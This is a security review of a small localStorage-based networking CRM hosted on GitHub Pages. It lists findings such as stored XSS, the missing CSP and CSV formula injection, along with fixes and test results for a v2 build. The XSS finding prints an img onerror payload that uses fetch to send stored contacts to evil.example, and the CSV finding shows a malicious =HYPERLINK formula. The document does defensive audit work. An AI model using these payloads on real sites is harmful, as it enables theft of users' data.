# Security & maintainability review — Networking-CRM

**Reviewed:** 22 November 2026 · **Scope:** the public repository at `AtulPrasad98/Networking-CRM`
(`main`, 5 commits, 2 files, 1,029 lines) and the live GitHub Pages deployment.

This review covers the code as it was published, not the v2 build in this folder. Each finding
states whether v2 fixes it.

---

## Summary

| Severity | Count | Theme |
| --- | --- | --- |
| High | 2 | Stored-data script injection; no Content-Security-Policy |
| Medium | 6 | Data-loss paths, third-party requests, shared-origin exposure, missing licence/CI |
| Low | 7 | Accessibility, responsiveness, date handling, repository hygiene |

Nothing here is an emergency: there is no server, no credentials and no user accounts, so the
blast radius is limited to whoever's browser holds the records. But two findings are worth
understanding, because they are the ones a reviewer or recruiter with a security background
would notice first.

---

## High

### H1 — Stored values are injected into the DOM as raw HTML (stored XSS)

`index.html` renders every record with template literals assigned to `innerHTML`, and the data is
interpolated unescaped:

```js
tbody.innerHTML = list.map(c => `<tr onclick="openDetail('${c.id}')">
  <td>${c.name}</td><td>${c.company || '—'}</td> …`).join('');
```

`c.name`, `company`, `role`, `notes`, `why`, `common`, `insight`, `warmup` and the month-grid
tooltip all reach `innerHTML` the same way. A name such as
`<img src=x onerror="fetch('https://evil.example/?d='+localStorage.getItem('crm_v2_contacts'))">`
executes on render, in the same origin as the app.

Two attack paths matter:

1. **Imported or hand-edited data.** There is no importer today, but exported CSV/JSON is
   designed to be pasted back, and `localStorage` can be edited from devtools or by another
   script on the origin.
2. **Shared origin.** GitHub Pages serves every project of an account from the single origin
   `https://atulprasad98.github.io`. Another project published there — or anything that can run
   script on it — can read this app's `localStorage`. That is why the origin boundary cannot be
   relied on for confidentiality.

`openDetail('${c.id}')` adds an attribute-context break-out: an `id` containing `'` escapes the
handler string. IDs come from `Date.now()`, so this is currently impractical, but the pattern is
the problem.

**Fix in v2:** all output goes through an `esc()` helper; there is no `innerHTML` of user data.
Row identity moved from an inline handler to `data-id` read at event time; IDs are validated
against `/^[\w-]{1,64}$/` before use.

### H2 — No Content-Security-Policy, and inline handlers everywhere

The page ships without CSP, and every interaction is an inline `onclick` attribute. Inline
handlers are exactly what a CSP exists to block, so the app cannot adopt one without a rewrite
of the event layer — and any injected markup gets to run with full privileges.

**Fix in v2:** a meta CSP with `default-src 'self'; script-src 'self'` (no `unsafe-inline`),
one delegated click listener, zero inline handlers, self-hosted fonts, and no inline styles.
Verified in a browser: zero CSP violations in the console, and an injected `<img onerror>` payload
renders as literal text.

---

## Medium

### M1 — One bad value can brick the app permanently

`JSON.parse(localStorage.getItem('crm_v2_contacts')||'[]')` runs at top level with no `try`. If
the stored string is corrupt (interrupted write, quota truncation, manual edit), the parse throws,
the script never executes, and every page is dead — including the export button, so the data
cannot be recovered from the UI.

**Fix in v2:** versioned schema, `try/catch` load with the unreadable payload preserved under
`nvcrm.v2.corrupt`, field-level coercion, and a JSON backup/restore path.

### M2 — No backup or restore; local storage is the only copy

The only export is CSV. Companies, insights, view state and every field not in the CSV header
cannot be recovered after clearing site data, using a different browser, or private mode.

**Fix in v2:** full JSON backup + restore, CSV retained, `QuotaExceededError` surfaced as a
plain-language message instead of a silent failure.

### M3 — Third-party request to Google on every visit

`fonts.googleapis.com` is loaded for both families. That discloses visitor IP and referrer to a
third party, adds a render-blocking round trip, and is a needless supply-chain dependency for a
portfolio piece.

**Fix in v2:** DM Sans and DM Mono are self-hosted as latin-subset woff2 (~276 KB total). No
third-party requests at all.

### M4 — No licence

A public repository with no licence is legally "all rights reserved". Recruiters, collaborators
and anyone wanting to reference the work have no permission to reuse it, and GitHub cannot show
a licence badge.

**Fix in v2:** MIT.

### M5 — No automated checks of any kind

No CI, no linter, no HTML validation, no tests. A single typo in a template literal silently
breaks a whole view; there is no way to know before a visitor sees it.

**Fix in v2:** ESLint (browser ES modules) + `html-validate`, wired into `.github/workflows/ci.yml`
and runnable locally with `npm run check`. Both pass on the v2 tree.

### M6 — CSV export is vulnerable to formula injection

Cells are quoted but quotes do not stop Excel or Sheets from evaluating a cell that begins with
`=`, `+`, `-` or `@`. A contact note of `=HYPERLINK("https://evil.example","click")` becomes a live
formula in the recipient's spreadsheet.

**Fix in v2:** leading `= + - @`, tab and CR are prefixed with `'` before quoting.

---

## Low

| # | Finding | Status in v2 |
| --- | --- | --- |
| L1 | No responsive layout at all — a 220 px fixed sidebar and four-column grid on a 375 px screen | Off-canvas nav, single-column forms, scrollable tables, tested at 375–1440 px |
| L2 | Body copy at 3.05:1 contrast (`--text3` #5a6070 on #0e0f11), used for 10–11 px labels; WCAG AA needs 4.5:1 | `--text3` raised to #848c9c (≈4.9:1) |
| L3 | Interactive `div`s and table rows: not focusable, not keyboard operable, no roles | Real `<button>`s; rows focusable with Enter/Space; skip link, visible focus rings, `aria-live` toast |
| L4 | `new Date('YYYY-MM-DD')` parses as UTC, so "follow-up today" can flip a day in IST-negative offsets or late-evening IST | Dates parsed from parts into local time |
| L5 | `ini(name)` crashes on an empty name (`p[0][0]` of `undefined`) | Guarded, returns `?` |
| L6 | Deleting a contact re-renders the contacts table regardless of the current view | Re-renders the active view; delete is undoable for 7 s |
| L7 | Repository hygiene: no `.gitignore`, no `SECURITY.md`, wiki enabled but empty, 5 commits with subjects like "Update README.md", no releases or tags | `.gitignore`, `SECURITY.md`, conventional commits + tags recommended |

---

## What a first-time visitor sees

Worth separating from security, because it affects how the project lands: the deployed app opens
to a completely empty dashboard. Every metric reads `0`, every table is empty, and the only way to
understand the product is to type data in by hand. For a portfolio piece that is the difference
between "this person built a CRM" and "this person built something I can't evaluate".

v2 seeds ten realistic contacts, five target companies and five insights on first visit, labels
them **Sample data** in the header, and offers a one-click clear (plus a toast action) so a real
user can start clean immediately.

---

## Suggested next steps

1. **Publish v2** by replacing the repository root with this folder, then confirm Pages redeploys.
2. **Add branch protection** on `main` (require the CI job to pass) — it makes the badge meaningful.
3. **Enable Dependabot** for the three dev dependencies; the workflow already gates on them.
4. **Add a Playwright smoke test** for add → follow-up → export once the app grows; that is the
   one gap left in the automated checks.
5. **Tag a release** (`v2.0.0`) so the repository has a downloadable, citable version.

---

## v2 build verification (22 November 2026)

Run against the v2 tree in this folder, served over HTTP in a real Chromium session.

### Continuous integration

| Check | Result |
| --- | --- |
| `.github/workflows/ci.yml` parses | valid — `CI` → job `check` → 5 steps |
| `npm ci` from a clean copy (no `node_modules`) | pass — 91 packages, no deprecation warnings |
| `npm run lint` (ESLint 10.15) | pass, 0 problems |
| `npm run validate:html` (html-validate 11.21) | pass, 0 problems |
| Lockfile in sync with `package.json` | yes |

Upgrading the linters from ESLint 9 / html-validate 9 to the current majors surfaced five
issues in the new code: two useless initialisations, a redundant assignment in a `catch`,
a `throw` missing its `cause`, and a password field using `autocomplete="off"`. All fixed;
both tools are clean at the current versions.

### Click path — every view and control

| Area | Checked | Result |
| --- | --- | --- |
| Navigation | all 9 destinations via sidebar and via URL hash | pass, title + active state + hash correct |
| Contacts | search, status filter, priority filter, 4 view tabs | pass — 10 all, 5 connected, 4 high; mentor 3 / recruiter 1 / consulting 3 |
| Add contact | empty submit rejected with a message; full record saved; unicode name (Åsa Lindqvist) | pass |
| Detail panel | opens from a click and from Enter on a focused row; Escape closes | pass |
| Edit | form pre-filled, heading changes, change persists to the table | pass |
| Delete | confirm → removed → Undo restores | pass |
| Companies | add, filter tabs, remove with confirm, Undo | pass |
| Insights | add, remove, `<b>` in the text renders literally | pass |
| Templates | all six expand; copy button reports "Copied ✓" | pass |
| Calendar | month navigation both directions; 35 cells; events clickable | pass |
| AI copilot | opens unconfigured with guidance; 6 providers; Ollama hides the key and shows base URL; missing model blocked; bad key returns a friendly error | pass |
| Data dialog | opens from the top bar; live counts; sample-data toggle; erase guarded by confirm | pass |

### Data paths

| Check | Result |
| --- | --- |
| JSON export | downloads `networking-crm-backup-YYYY-MM-DD.json`; import of the same file restores records, companies and insights |
| CSV export | 18 columns, unicode preserved; a note beginning `=HYPERLINK(...)` is exported as `'=HYPERLINK(...)` — formula injection blocked |
| Malicious import fixture | `<script>` and `<img onerror>` render as text, no execution; `javascript:` LinkedIn URL produces no link; `__proto__` payload does not pollute `Object.prototype`; unknown fields dropped; invalid id replaced with a generated one |
| Persistence | reload keeps records, view and demo flag |
| Storage reset | first-time visit re-seeds sample data and shows the label |

### Responsive and accessibility

| Check | Result |
| --- | --- |
| 375 px width | drawer opens, closes after navigation, closes on scrim tap, `aria-expanded` tracks state, copilot is full-width, **zero** horizontal page overflow |
| Keyboard | rows focusable, Enter opens, Escape closes; skip link present; visible focus ring |
| Contrast | dimmest body text ≈ 4.9:1 (AA) |
| Console | zero errors and zero CSP violations across the whole pass |

### Not verified

- **A live model response.** All four provider preflights were checked from the command line and
  allow browser origins (OpenAI reflects the origin, Anthropic returns `*` with the direct-browser
  header, OpenRouter `*`, Gemini reflects the origin), but this sandbox's browser cannot reach
  external APIs, so streaming and the proposal/apply loop have not been exercised against a real key.
- **Safari and Firefox.** Chromium only.
- **Screen-reader output.** Structure and ARIA were reviewed; no assistive technology was run.
